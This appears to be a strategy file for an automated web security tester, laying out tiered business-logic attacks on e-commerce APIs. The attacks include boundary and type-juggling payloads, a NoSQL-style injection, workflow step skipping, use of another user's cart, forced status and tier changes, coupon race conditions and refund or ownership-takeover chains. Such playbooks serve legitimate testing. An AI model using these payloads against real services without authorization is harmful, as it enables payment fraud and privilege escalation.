---
type: business_logic
max_iterations: 4
---

# Business Logic Refinement Strategy

## Tier 1: Canonical boundary / negative values

```
# Numeric boundary
qty=-1, qty=0, qty=0.001, qty=999999999
amount=-100, amount=0, amount=2147483648

# String/type juggling on numeric fields
qty="abc", qty=null, qty=[], qty={}
price="-1", price="0e0", price="1e-308"

# Status / enum boundary
status="confirmed,refunded", status=null, status=""

# Coupon / discount stacking (single-use suspected)
{"coupons":["WELCOME10","WELCOME10"]}        # same code twice
{"coupons":["WELCOME10","FLASH50","VIP20"]}  # 3 supposedly exclusive
```

**成功条件**: oracle signal-a (invariant_violated) AND signal-b (server_accepted_invalid_input) confirmed。
**次 tier トリガー**: status 400/422 で全弾 reject (validation works) OR post_state unchanged。

## Tier 2: Type juggling / serialization tricks

```
# String → number coercion
qty="-5"           # strict parser may accept; loose parser sees -5
price="-1.0e2"     # exponent form
amount=" 100 "     # whitespace padding
balance="0x100"    # hex (256)
balance="0o12"     # octal (10)

# Array vs scalar
qty=[5,5,5]        # PHP / some Node.js stacks reduce array to int
qty={"$gt":0}      # NoSQL injection style

# JSON re-serialization
{"qty":5,"qty":-5}        # duplicate key (last-wins vs first-wins)
{"qty":5}{"qty":-5}       # NDJSON / smuggled second body

# Content-Type confusion
Content-Type: application/x-www-form-urlencoded
body: qty=5&qty=-5
```

**成功条件**: 1 つでも variant で oracle confirmed。
**次 tier トリガー**: 全 variant で 400/422 OR baseline と同じ post_state。

## Tier 3: Workflow step skip / reordering

```
# Skip steps
expected: cart_add → address_set → payment_authorize → checkout
attack:   cart_add → checkout                              (skip 2 steps)
attack:   checkout                                          (skip 3 steps)

# Reorder
attack:   payment_authorize → cart_add → checkout
attack:   checkout → cart_add → checkout                   (re-checkout)

# Resource ID injection in skipped step
POST /api/checkout
body: {"cart_id":"<other_user_cart_id>"}                  # use someone else's cart

# State machine bypass
PUT /api/orders/<id>/status
body: {"status":"shipped"}                                  # without payment

PUT /api/users/<id>/tier
body: {"tier":"premium"}                                    # without billing event

# Idempotency-key reuse
POST /api/payments
Idempotency-Key: same-key
body 1: {"amount":100}
body 2: {"amount":-50}                                      # second succeeds with negative

# Multi-step concurrency
T1: POST /api/cart/coupon (apply WELCOME10)  ─┐ both in-flight
T2: POST /api/cart/coupon (apply WELCOME10)  ─┘ before idempotency check
```

**成功条件**: oracle signal-c (state_change_persisted) confirmed AND post_state が control_baseline から逸脱。
**次 tier トリガー**: workflow_state_invalid メッセージで全弾拒否。

## Tier 4: Cross-endpoint chain / Privilege drift

```
# Combine 2-3 endpoints to produce impossible state

# A. Refund-after-shipped
POST /api/orders/<id>/refund    (initiate refund)
POST /api/orders/<id>/ship      (ship anyway)
→ both succeed: customer keeps item AND money refunded

# B. Coupon-after-redeem
POST /api/cart/checkout         (redeem coupon, decrement stock)
POST /api/cart/coupons          (apply coupon retroactively)
→ price reduces but stock already deducted

# C. Privilege drift via role-tagged endpoint
POST /api/teams/<id>/members    (add self as member)
POST /api/teams/<id>/transfer   (transfer ownership to self via member endpoint)
→ owner change without owner authorization

# D. Subscription cancel + use
POST /api/subscriptions/<id>/cancel
GET  /api/premium-content       (still works in cached session)
→ cancellation refunded + content access retained

# E. Currency / FX exploitation
POST /api/wallet/deposit  body: {"currency":"BTC","amount":1.0}
POST /api/wallet/withdraw body: {"currency":"USD","amount":1}    # 1 BTC = 1 USD bug
```

**成功条件**: oracle confirmed via cross-endpoint state diff。
**尽きたら**: `refuted_with_all_tiers` → defense analysis へ。

## Tier Priority Rules

- 前回 oracle が **server_rejects_invalid_input (r1)** → Tier 2 (encoding / type juggling)
- **idempotency_or_workflow_lock (r2)** → Tier 3 (workflow skip with valid prerequisites)
- **post_state_unchanged (r3)** → Tier 3 (multi-step) または Tier 4 (cross-endpoint chain)
- **coupon_exclusivity_enforced (r4)** → Tier 4 (refund-after-redeem 等の chain)
- **response_500_or_timeout (i1)** → Tier 2 (より穏やかな payload で観察)
- **state_change_partial (i2)** → Tier 3 (multi-step に格上げ)
- **workflow_step_skipped_but_no_persist (i3)** → Tier 3 (header / state token 偽造)
- **partial_currency_underflow (i4)** → Tier 1 で反復 (累積させて invariant を破る)

## tooling 推奨

- HTTP/2 single-packet attack (Tier 3 後半 / Tier 4): Burp Turbo Intruder, h2t.py, aiohttp `asyncio.gather`
- 状態スナップショット差分: `jq -S . before.json > /tmp/b.json && jq -S . after.json > /tmp/a.json && diff /tmp/b.json /tmp/a.json`
- Multi-account orchestration: Postman collection +環境変数で攻撃者・被害者・admin を切り替え
